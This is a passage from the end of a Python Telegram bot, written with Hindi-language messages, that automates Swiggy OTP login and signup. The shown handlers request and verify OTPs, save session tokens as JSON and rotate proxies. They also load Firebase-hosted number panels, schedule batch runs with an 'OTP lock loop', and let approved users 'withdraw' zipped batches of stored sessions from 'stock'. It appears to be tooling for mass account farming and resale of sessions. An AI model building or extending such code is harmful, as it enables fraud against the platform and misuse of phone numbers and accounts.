    if context.user_data.get("awaiting_schedule_day"):
        day = context.user_data.pop("awaiting_schedule_day")
        if txt.lower() in ("/cancel", "cancel"):
            await update.message.reply_text("Cancelled.", reply_markup=main_keyboard(uid)); return
        m = re.fullmatch(r"(\d{1,2}):(\d{2})", txt)
        if not m:
            await update.message.reply_text("❌ Invalid time format. 24-hour format में भेजें, जैसे `18:30` या `09:00`:", parse_mode="Markdown")
            context.user_data["awaiting_schedule_day"] = day
            return
        hh, mm = int(m.group(1)), int(m.group(2))
        if not (0 <= hh <= 23 and 0 <= mm <= 59):
            await update.message.reply_text("❌ Time 00:00 से 23:59 के बीच होना चाहिए।")
            context.user_data["awaiting_schedule_day"] = day
            return
        now = datetime.now()
        target_dt = now.replace(hour=hh, minute=mm, second=0, microsecond=0)
        if day == "tomorrow":
            target_dt += timedelta(days=1)
        run_at = target_dt - timedelta(hours=3)
        if run_at <= now:
            run_at = now + timedelta(seconds=5)
        if schedule_task and not schedule_task.done():
            schedule_task.cancel()
        target_label = target_dt.strftime("%Y-%m-%d %H:%M")
        run_label = run_at.strftime("%Y-%m-%d %H:%M")
        schedule_info = f"{target_label} (runs at {run_label})"
        schedule_task = asyncio.create_task(_scheduled_job(context.application, chat_id, run_at, target_label))
        await update.message.reply_text(
            f"✅ *Schedule Set!*\nTarget Time: `{target_label}`\n"
            f"Script Run (3h prior): `{run_label}`\n\n"
            f"उस समय बैच चलकर JSON बनेगा और 3-घंटे का OTP लॉक लूप ऑटोमैटिक शुरू हो जाएगा।",
            parse_mode="Markdown", reply_markup=main_keyboard(uid))
        return

    if context.user_data.get("awaiting_txt_convert"):
        if txt.lower() in ("/cancel", "cancel"):
            context.user_data.pop("awaiting_txt_convert", None)
            await update.message.reply_text("✅ Convert to TXT मोड बंद कर दिया गया है।", reply_markup=main_keyboard(uid))
            return
        await update.message.reply_text(
            "📎 कृपया कोई **फाइल (Document)** भेजें जिसे आप `.txt` में बदलना चाहते हैं।\n(बंद करने के लिए `/cancel` भेजें)",
            parse_mode="Markdown")
        return

    if context.user_data.get("awaiting_proxy_add"):
        if txt.lower() in ("/cancel", "cancel"):
            context.user_data.pop("awaiting_proxy_add", None)
            await update.message.reply_text("Cancelled.", reply_markup=main_keyboard(uid)); return
        added, errors = [], []
        for line in txt.splitlines():
            line = line.strip()
            if not line: continue
            ok, msg = proxy_add(line)
            (added if ok else errors).append(msg if ok else f"{line[:40]}: {msg}")
        context.user_data.pop("awaiting_proxy_add", None); plist = proxy_list()
        body = []
        if added:
            body.append(f"✅ *Added {len(added)}:*"); body += [f"• `{mask_proxy(a)}`" for a in added]
        if errors:
            body.append(f"\n❌ *Skipped {len(errors)}:*"); body += [f"• {e}" for e in errors]
        body.append(f"\n🌐 Total proxies: *{len(plist)}*")
        await _send_long_msg(update.message, "\n".join(body), reply_markup=main_keyboard(uid)); return
    if context.user_data.get("await_withdraw"):
        if txt.lower() in ("/cancel", "cancel"):
            context.user_data.pop("await_withdraw", None)
            await update.message.reply_text("Cancelled.", reply_markup=main_keyboard(uid)); return
        digits = re.sub(r"\D", "", txt); stock = len(ready_json_files())
        if not digits: await update.message.reply_text(f"Number bhejo. Stock {stock}."); return
        qty = int(digits)
        if qty < 1 or qty > stock: await update.message.reply_text(f"Stock {stock}. 1 se {stock} tak bhejo."); return
        context.user_data.pop("await_withdraw", None); files = take_json_files(qty)
        bio = io.BytesIO()
        with zipfile.ZipFile(bio, "w", zipfile.ZIP_DEFLATED) as zf:
            for path in files: zf.write(path, arcname=os.path.basename(path))
        bio.seek(0)
        bio.name = f"{uid}_{qty}.zip"
        await update.message.reply_document(document=bio, filename=bio.name,
                                            caption=f"Withdrew {qty}. Left {len(ready_json_files())}."); return
    if context.user_data.get("awaiting_fb_add"):
        context.user_data["awaiting_fb_add"] = False
        added, errors = [], []
        for pl in _collect_panels_from_text(txt):
            try: add_firebase_url(pl); added.append(_normalize_fb_url(pl))
            except Exception: pass
        if not added:
            for c in re.split(r"[\s,]+", txt):
                c = c.strip()
                if not c: continue
                try:
                    url = _normalize_fb_url(c); add_firebase_url(url); added.append(url)
                except ValueError as e: errors.append(f"{c}: {e}")
        msg = []
        if added:
            msg.append("✅ *Added:*"); msg += [f"• `{_short(u)}`" for u in added]
        if errors:
            msg.append("\n❌ *Skipped:*"); msg += [f"• {e}" for e in errors]
        total_urls = load_firebase_urls()
        msg.append(f"\n🔥 Total saved: *{len(total_urls)}*")
        await _send_long_msg(update.message, "\n".join(msg), reply_markup=main_keyboard(uid)); return
    manual = context.user_data.get("manual")
    if manual:
        step = manual.get("step")
        if step == "phone":
            phone = _clean_phone(txt)
            if not phone:
                await update.message.reply_text("❌ **Invalid Number!** Kripya theek 10 अंकों ka mobile number bhejein:", parse_mode="Markdown"); return
            status_msg = await update.message.reply_text(f"⏳ Requesting OTP for `{phone}`...", parse_mode="Markdown")
            res = await request_otp(phone)
            if not res.get("ok"):
                await status_msg.edit_text(f"❌ **OTP Send Failed:** {res.get('msg')}", parse_mode="Markdown")
                context.user_data.pop("manual", None); return
            manual["phone"] = phone; manual["pending"] = res; manual["step"] = "login_otp"
            context.user_data["manual"] = manual
            await status_msg.edit_text(f"✅ **OTP Sent Successfully!** 🚀\n📱 Number: `{phone}`\n\n💬 Kripya ab apna **OTP code** yahan enter karein:", parse_mode="Markdown"); return
        if step == "login_otp":
            otp = re.sub(r"\D", "", txt)
            if not (4 <= len(otp) <= 8):
                await update.message.reply_text("❌ Valid OTP bhejo."); return
            pending = manual.get("pending") or {}; phone = manual.get("phone") or ""
            status_msg = await update.message.reply_text("⏳ Verifying OTP with Swiggy server...")
            res = await verify_otp(pending, otp, name=SIGNUP_NAME)
            if not res.get("ok"):
                await status_msg.edit_text(f"❌ **Verification Failed:** {res.get('msg')}", parse_mode="Markdown")
                context.user_data.pop("manual", None); return
            session = res["session"]; _ensure_token(session); txt_json = session_json_text(session)
            await _push_json(context.bot, chat_id, phone, txt_json)
            await status_msg.edit_text(
                f"🎉 **Login Successful!** ✨\n━━━━━━━━━━━━━━━━━━━━━━\n"
                f"📱 Mobile: `{phone}`\n🆔 Customer ID: `{session.get('customerId')}`\n\n"
                f"```json\n{txt_json}\n```", parse_mode="Markdown")
            context.user_data.pop("manual", None); return
    await update.message.reply_text("🤷 Use keyboard buttons.", reply_markup=main_keyboard(uid))

# ─── CALLBACKS ───
async def schedule_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    if q.message and q.message.chat.type != "private":
        await q.answer("🚫 Private DM only.", show_alert=True); return
    if not is_approved(q.from_user.id):
        await q.answer("🚫 Access Denied.", show_alert=True); return
    await q.answer()
    data = q.data or ""
    if data == "sch:stop":
        count = stop_all_automation()
        await q.edit_message_text(f"🛑 *Automation Stopped.*\nTotal cancelled tasks: `{count}`", parse_mode="Markdown")
        return
    if data in ("sch:today", "sch:tomorrow"):
        day = data.split(":", 1)[1]
        context.user_data["awaiting_schedule_day"] = day
        await q.edit_message_text(
            f"⏰ *{day.title()}* के लिए टाइम भेजें (24-hour format, जैसे `18:30` या `09:00`):\n"
            f"बॉट उस टाइम से **ठीक 3 घंटे पहले** रन करके JSON बनाएगा और 3-घंटे वाला OTP लूप चालू रखेगा।",
            parse_mode="Markdown")

async def fb_del_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    if q.message and q.message.chat.type != "private":
        await q.answer("🚫 Private DM only.", show_alert=True); return
    if not is_approved(q.from_user.id):
        await q.answer("🚫 Access Denied.", show_alert=True); return
    await q.answer()
    data = q.data or ""; urls = load_firebase_urls()
    if data == "fb_del_all": clear_firebase_urls(); await q.edit_message_text("🗑 All removed."); return
    if data.startswith("fb_del:"):
        try: idx = int(data.split(":", 1)[1])
        except ValueError: await q.edit_message_text("❌ Invalid."); return
        if 0 <= idx < len(urls):
            removed = urls.pop(idx); save_firebase_urls(urls)
            await q.edit_message_text(f"🗑 Removed `{_short(removed)}`\nRemaining: *{len(urls)}*", parse_mode="Markdown")

async def proxy_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    if q.message and q.message.chat.type != "private":
        await q.answer("🚫 Private DM only.", show_alert=True); return
    if not is_approved(q.from_user.id):
        await q.answer("🚫 Access Denied.", show_alert=True); return
    await q.answer()
    data = q.data or ""
    if data == "px:add":
        context.user_data["awaiting_proxy_add"] = True
        await q.edit_message_text(
            "📥 Send one or more proxies, one per line:\n"
            "• `http://user:pass@host:port`\n• `socks5://host:port`\n• `host:port`\n• `host:port:user:pass`\n\n"
            "Send `/cancel` to abort.", parse_mode="Markdown"); return
    if data == "px:clear": proxy_clear(); await q.edit_message_text("🧹 All proxies cleared."); return
    if data == "px:rm":
        plist = proxy_list()
        if not plist: await q.edit_message_text("No proxies to remove."); return
        rows = []
        for i, p in enumerate(plist[:20]):
            rows.append([InlineKeyboardButton(f"❌ {mask_proxy(p)}", callback_data=f"px:del:{i}")])
        rows.append([InlineKeyboardButton("◀️ Back", callback_data="px:back")])
        await q.edit_message_text("Pick to remove:", reply_markup=InlineKeyboardMarkup(rows)); return
    if data.startswith("px:del:"):
        idx = int(data.split(":")[2]); ok, msg = proxy_remove(idx); plist = proxy_list()
        body = (f"🗑 Removed: `{mask_proxy(msg)}`\n" if ok else f"❌ {msg}\n") + f"Remaining: *{len(plist)}*"
        await q.edit_message_text(body, parse_mode="Markdown"); return
    if data == "px:back":
        plist = proxy_list(); lines = [f"🌐 *Proxies:* {len(plist)}"]
        if plist:
            for i, p in enumerate(plist[:20], 1): lines.append(f"{i}. `{mask_proxy(p)}`")
        else: lines.append("_None configured._")
        kb = InlineKeyboardMarkup([
            [InlineKeyboardButton("➕ Add", callback_data="px:add"),
             InlineKeyboardButton("🗑 Remove", callback_data="px:rm")],
            [InlineKeyboardButton("🧹 Clear ALL", callback_data="px:clear")],
        ])
        await q.edit_message_text("\n".join(lines), parse_mode="Markdown", reply_markup=kb); return

async def admin_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    if q.message and q.message.chat.type != "private":
        await q.answer("🚫 Private DM only.", show_alert=True); return
    uid = q.from_user.id if q.from_user else 0
    if not is_approved(uid):
        await q.answer("🚫 Access Denied.", show_alert=True); return
    await q.answer()
    data = q.data or ""
    if data == "adm:close": await q.edit_message_text("Closed."); return
    if data == "adm:clear_fb":
        await q.edit_message_text("⚠️ *Clear ALL Firebase URLs?*", parse_mode="Markdown",
            reply_markup=InlineKeyboardMarkup([[
                InlineKeyboardButton("✅ Yes, clear", callback_data="adm:clear_fb_yes"),
                InlineKeyboardButton("❌ Cancel", callback_data="adm:panel")]])); return
    if data == "adm:clear_fb_yes":
        clear_firebase_urls()
        await q.edit_message_text("🔥 *All Firebase URLs cleared.*", parse_mode="Markdown", reply_markup=admin_keyboard()); return
    if data == "adm:panel":
        await q.edit_message_text(
            f"🛠 *Admin Panel*\n"
            f"Admin ID: `{', '.join(str(a) for a in sorted(ADMIN_IDS))}`\n"
            f"Mode: *Private DM Only*",
            parse_mode="Markdown", reply_markup=admin_keyboard()); return

# ─── MAIN ───
def main():
    active_sessions.clear()
    load_bot_users(); load_stale(); load_done_phones(); load_proxies_into_memory()

    def _exc_handler(loop, context):
        msg = context.get("message", "")
        if any(x in msg for x in ("GeneratorExit", "Task was destroyed", "never retrieved")): return
        loop.default_exception_handler(context)
    try:
        loop = asyncio.get_event_loop(); loop.set_exception_handler(_exc_handler)
    except Exception: pass

    app = Application.builder().token(BOT_TOKEN).build()
    app.add_handler(CommandHandler("start", start_cmd, filters=filters.ChatType.PRIVATE))
    app.add_handler(MessageHandler(
        filters.ChatType.PRIVATE & filters.Regex(
            r"^(🚀 Run Batch|⏰ Schedule|✍️ Manual|📄 Convert to TXT|📊 Status|"
            r"➕ Add Firebase|📋 List Firebase|➖ Remove Firebase|"
            r"🌐 Proxies|📤 Withdraw|🚪 Reset|🛠 Admin Panel|🛑 Stop Batch)$"),
        button_handler))
    app.add_handler(MessageHandler(filters.ChatType.PRIVATE & filters.Document.ALL, document_handler))
    app.add_handler(MessageHandler(filters.ChatType.PRIVATE & filters.TEXT & ~filters.COMMAND, free_text_handler))
    app.add_handler(CallbackQueryHandler(schedule_callback, pattern=r"^sch:"))
    app.add_handler(CallbackQueryHandler(fb_del_callback, pattern=r"^fb_del"))
    app.add_handler(CallbackQueryHandler(proxy_callback, pattern=r"^px:"))
    app.add_handler(CallbackQueryHandler(admin_callback, pattern=r"^adm:"))
    log.info(f"🌐 v5 private DM ready · admins={sorted(ADMIN_IDS)} · proxies={len(PROXY_LIST)} · name={SIGNUP_NAME} · sms_wait={int(SMS_WAIT_TIMEOUT)}s")
    app.run_polling(allowed_updates=Update.ALL_TYPES)

if __name__ == "__main__":
    main()
